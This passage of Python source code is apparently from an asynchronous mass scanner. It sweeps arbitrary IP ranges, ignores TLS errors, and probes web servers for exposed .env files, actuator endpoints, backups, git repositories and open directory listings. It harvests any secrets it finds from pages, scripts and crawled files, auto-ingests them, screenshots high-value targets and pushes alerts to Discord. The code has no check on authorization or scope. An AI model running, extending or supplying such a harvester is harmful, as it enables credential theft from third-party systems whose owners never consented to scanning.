                    'has_login': has_login,
                    'timestamp': datetime.now().isoformat(),
                    'is_directory_listing': is_dir_listing,
                    'status_code': response.status,
                    'vulnerabilities': vulns,
                    'active_probe_findings': active_findings,
                    'category': category
                }

                # Aggregate secrets discovered through all channels (inline/JS,
                # git, exposed paths) into a single deduplicated bundle, then
                # auto-ingest at the end.
                aggregated_secrets = []
                agg_seen = set()

                def _collect_secrets(new_findings):
                    for f in new_findings:
                        key = (f.get('type'), f.get('full_value') or f.get('value'))
                        if key in agg_seen:
                            continue
                        agg_seen.add(key)
                        aggregated_secrets.append(f)

                # Tech fingerprinting (headers + body).
                technologies = fingerprint_technologies(dict(response.headers), content, server)
                if technologies:
                    result['technologies'] = technologies

                # Inline HTML + linked same-origin JS secret scanning.
                try:
                    inline_findings = await scan_page_and_assets(session, url, content, soup)
                    _collect_secrets(inline_findings)
                except Exception as e:
                    print(f"[INLINE SCAN] Error for {url}: {e}")

                # Sensitive path probes (.env, actuator, backups, ...).
                try:
                    exposed = await probe_sensitive_paths(session, url)
                    if exposed:
                        result['exposed_paths'] = [
                            {k: v for k, v in e.items() if k != 'secrets'} for e in exposed
                        ]
                        result['has_exposed_paths'] = True
                        for e in exposed:
                            _collect_secrets(e.get('secrets', []))
                        print(f"[EXPOSED] {url} - {len(exposed)} sensitive path(s)")
                except Exception as e:
                    print(f"[PATH PROBE] Error for {url}: {e}")

                # Async git exposure check
                git_exposure = await async_check_git_exposure(session, url)
                if git_exposure and git_exposure.get('exposed'):
                    result['git_exposure'] = git_exposure
                    result['has_git_exposure'] = True
                    result['category'] = 'git_exposure'
                    self.stats['git_exposures'] += 1

                    if git_exposure.get('potential_secrets'):
                        _collect_secrets(git_exposure['potential_secrets'])

                # Persist + ingest aggregated secrets from inline/JS/path/git.
                if aggregated_secrets:
                    result['has_secrets'] = True
                    result['secrets'] = {
                        'total_secrets': len(aggregated_secrets),
                        'findings': aggregated_secrets,
                    }
                    ingest_secret_findings(result['secrets'], url)

                # If directory listing, crawl it for interesting files
                if is_dir_listing:
                    print(f"[DIRECTORY] Found at {url}, crawling...")
                    crawler = DirectoryCrawler(url)
                    # DirectoryCrawler uses blocking `requests`; running it inline
                    # would freeze the entire event loop (and every other in-flight
                    # target) for the full recursive crawl. Offload to a thread.
                    findings = await loop.run_in_executor(None, crawler.crawl_directory, url)

                    if findings:
                        result['findings'] = findings
                        result['findings_count'] = len(findings)

                        # Merge directory-file secrets into anything already found
                        # via inline/JS/path/git scanning (don't clobber).
                        for finding in findings:
                            if finding.get('has_secrets') and finding.get('secrets'):
                                _collect_secrets(finding['secrets']['findings'])

                        if aggregated_secrets:
                            result['has_secrets'] = True
                            result['secrets'] = {
                                'total_secrets': len(aggregated_secrets),
                                'findings': aggregated_secrets,
                            }

                        self.stats['interesting_findings'] += len(findings)
                    else:
                        result['findings'] = []
                        result['findings_count'] = 0

                # Screenshot only for high-value results: an OPEN DIRECTORY that
                # contains sensitive files/secrets, OR a CONFIRMED critical/high
                # vuln. Never for plain pages or login pages.
                confirmed_vuln = any(
                    f.get('confirmed') and str(f.get('severity', '')).upper() in ('CRITICAL', 'HIGH')
                    for f in active_findings
                )
                has_sensitive = result.get('findings_count', 0) > 0 or result.get('has_secrets')
                worth_screenshot = (is_dir_listing and has_sensitive) or confirmed_vuln
                screenshot_path = None
                if worth_screenshot:
                    try:
                        loop = asyncio.get_event_loop()
                        screenshot_b64, screenshot_path = await loop.run_in_executor(None, take_screenshot, url)
                        if screenshot_b64:
                            result['screenshot'] = screenshot_b64
                    except Exception as e:
                        print(f"[SCREENSHOT] Error for {url}: {e}")

                # Discord notification (with screenshot) for directory findings
                if is_dir_listing and result.get('findings'):
                    send_discord_notification(result['findings'], url, vulns,
                                              active_probe_findings=active_findings,
                                              screenshot_path=screenshot_path)

                # Determine if interesting
                has_vulns = len(vulns) > 0
                has_active_findings = len(active_findings) > 0
                has_git = result.get('has_git_exposure', False)
                has_findings = result.get('findings_count', 0) > 0
                has_secrets = result.get('has_secrets', False)
                has_exposed = result.get('has_exposed_paths', False)
                is_interesting = (has_vulns or has_active_findings or has_login or
                                  is_dir_listing or has_git or has_findings or
                                  has_secrets or has_exposed)

                if not is_interesting:
                    return None

                return result

        except asyncio.TimeoutError:
            return None
        except aiohttp.ClientError as e:
            # Network errors are common, log only if verbose
            return None
        except Exception as e:
            # Log unexpected errors
            db.log_error('SCANNER', f'Unexpected error checking {ip}:{port}', str(e), error_type=type(e).__name__)
            return None

    async def scan_target(self, session: aiohttp.ClientSession, ip: str, port: int):
        """Scan a single IP:port target"""
        async with self.semaphore:
            if not self.running:
                return None

            self.stats['total_scanned'] += 1
            self.stats['current_ip'] = ip
            self.stats['last_activity'] = time.time()

            # Report progress periodically
            if self.stats['total_scanned'] <= 100 or self.stats['total_scanned'] % 100 == 0:
                if self.callback:
                    self.callback({'type': 'stats', 'data': self.stats})

            try:
                # Check if port is open
                if await self.check_port_async(ip, port):
                    # Bound the whole per-target pipeline so a single slow/hostile
                    # target can never pin this concurrency slot forever (the most
                    # common cause of the scanner appearing to "hang").
                    result = await asyncio.wait_for(
                        self.check_website_async(session, ip, port),
                        timeout=self.target_timeout,
                    )
                    if result:
                        self.results.append(result)
                        self.stats['webservers_found'] += 1

                        if result.get('is_directory_listing'):
                            self.stats['directory_listings'] += 1

                        print(f"[FOUND] {result['url']} - {result['title']}")

                        if result.get('has_git_exposure'):
                            print(f"        [CRITICAL] Git repository exposed!")

                        # Save to database
                        db.save_finding(result)

                        if self.callback:
                            self.callback({'type': 'result', 'data': result})

                        return result
            except asyncio.TimeoutError:
                print(f"[TIMEOUT] {ip}:{port} exceeded {self.target_timeout}s pipeline budget, skipping")
                db.log_warning('SCANNER', f'Target {ip}:{port} timed out after {self.target_timeout}s')
            except Exception as e:
                db.log_error('SCANNER', f'scan_target error for {ip}:{port}',
                             str(e), error_type=type(e).__name__)
            finally:
                # Refresh heartbeat on completion so the API can distinguish a
                # working scanner (recent activity) from a stalled one.
                self.stats['last_activity'] = time.time()

            return None

    async def scan_ip_range_async(self, ip_range: str):
        """Async scan of an IP range"""
        if not self.running:
            return

        print(f"[ASYNC SCAN] Starting scan of {ip_range}")
        self.stats['current_ip_range'] = ip_range

        # Parse IP range
        ips_to_scan = []
        if '-' in ip_range:
            start_ip, end_ip = ip_range.split('-')
            start = ipaddress.IPv4Address(start_ip.strip())
            end = ipaddress.IPv4Address(end_ip.strip())
            current = start
            while current <= end:
                ips_to_scan.append(str(current))
                current += 1
        elif '/' in ip_range:
            network = ipaddress.ip_network(ip_range.strip())
            ips_to_scan = [str(ip) for ip in network.hosts()]
        else:
            ips_to_scan = [ip_range.strip()]

        # Build target list
        targets = [(ip, port) for ip in ips_to_scan for port in self.ports]
        random.shuffle(targets)

        total_checks = len(targets)
        print(f"[INFO] Scanning {len(ips_to_scan)} IPs across {len(self.ports)} ports ({total_checks} total checks)")

        # Create semaphore for concurrency control
        self.semaphore = asyncio.Semaphore(self.max_concurrent)

        # Create SSL context that ignores certificate errors
        ssl_context = ssl.create_default_context()
        ssl_context.check_hostname = False
        ssl_context.verify_mode = ssl.CERT_NONE

        # Create aiohttp session with connection pooling
        connector = aiohttp.TCPConnector(
            limit=self.max_concurrent,
            limit_per_host=10,
            ssl=ssl_context
        )

        try:
            async with aiohttp.ClientSession(
                connector=connector,
                headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
            ) as session:
                # Create tasks for all targets
                tasks = [self.scan_target(session, ip, port) for ip, port in targets]

                # Run with progress and capture exceptions
                results = await asyncio.gather(*tasks, return_exceptions=True)

                # Log any exceptions that occurred
                exception_count = 0
                for result in results:
                    if isinstance(result, Exception):
                        exception_count += 1
                        if exception_count <= 5:  # Only log first 5 to avoid spam
                            db.log_error('SCANNER', f'Task exception in range {ip_range}',
                                        str(result), ip_range=ip_range, error_type=type(result).__name__)

                if exception_count > 5:
                    db.log_warning('SCANNER', f'Suppressed {exception_count - 5} additional exceptions',
                                  ip_range=ip_range)

        except Exception as e:
            db.log_error('SCANNER', f'Fatal error scanning range {ip_range}',
                        str(e), ip_range=ip_range, error_type=type(e).__name__)

        if self.callback:
            self.callback({'type': 'stats', 'data': self.stats})

    def scan_ip_range(self, ip_range: str, max_workers: int = 200):
        """Synchronous wrapper for async scanning"""
        self.max_concurrent = max_workers
        asyncio.run(self.scan_ip_range_async(ip_range))

    def scan_from_file(self, input_file: str, max_workers: int = 200):
        """Scan IP ranges from a file using async scanning"""
        print(f"[FILE] Reading IP ranges from {input_file}")
        self.running = True
        self.max_concurrent = max_workers

        try:
            with open(input_file, 'r') as f:
                lines = f.readlines()

            valid_lines = [l.strip() for l in lines if l.strip() and not l.strip().startswith('#')]
            random.shuffle(valid_lines)
            print(f"[INFO] Found {len(valid_lines)} IP ranges to scan (randomized order)")

            for idx, line in enumerate(valid_lines, 1):
                if not self.running:
                    break
                print(f"\n[{idx}/{len(valid_lines)}] Processing range: {line}")
                self.scan_ip_range(line, max_workers)

            print(f"\n[COMPLETE] Async scan finished!")
            print(f"  Total checked: {self.stats['total_scanned']}")
            print(f"  Webservers: {self.stats['webservers_found']}")
            print(f"  Open directories: {self.stats['directory_listings']}")
            print(f"  Git exposures: {self.stats['git_exposures']}")
            print(f"  Sensitive files: {self.stats['interesting_findings']}")

            Path("results").mkdir(exist_ok=True)
            timestamp = int(time.time())
            result_file = f'results/async_scan_{timestamp}.json'
            with open(result_file, 'w') as f:
                json.dump({
                    'stats': self.stats,
                    'results': self.results,
                    'timestamp': datetime.now().isoformat()
                }, f, indent=2)

            print(f"\n[SAVED] Results saved to {result_file}")
            db.log_info('SCANNER', f'Scan completed: {self.stats["total_scanned"]} checked, {self.stats["webservers_found"]} found')

        except FileNotFoundError:
            error_msg = f"Input file not found: {input_file}"
            print(f"[ERROR] {error_msg}")
            db.log_error('SCANNER', error_msg, error_type='FileNotFoundError')
        except Exception as e:
            error_msg = f"Error during scan: {str(e)}"
            print(f"[ERROR] {error_msg}")
            db.log_error('SCANNER', error_msg, str(e), error_type=type(e).__name__)

    def stop(self):
        self.running = False
        print("[STOP] Async scan stopped")
        db.log_info('SCANNER', 'Scan stopped by user')